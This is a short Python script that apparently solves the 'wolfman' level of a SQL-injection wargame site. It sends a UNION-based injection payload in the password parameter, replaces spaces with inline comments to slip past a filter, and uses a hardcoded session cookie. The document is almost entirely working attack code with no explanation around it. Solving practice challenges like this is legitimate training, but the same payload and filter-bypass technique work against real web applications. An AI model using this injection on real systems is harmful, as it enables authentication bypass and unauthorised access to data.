import requests

url = "https://los.rubiya.kr/chall/wolfman_4fdc56b75971e41981e3d1e2fbe9b7f7.php"

payload = "' union select 'admin' #"

res = requests.get(url, params={
    'pw': payload.replace(" ", '/**/')
}, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

if 'clear' in res.text.lower():
    print("> Success")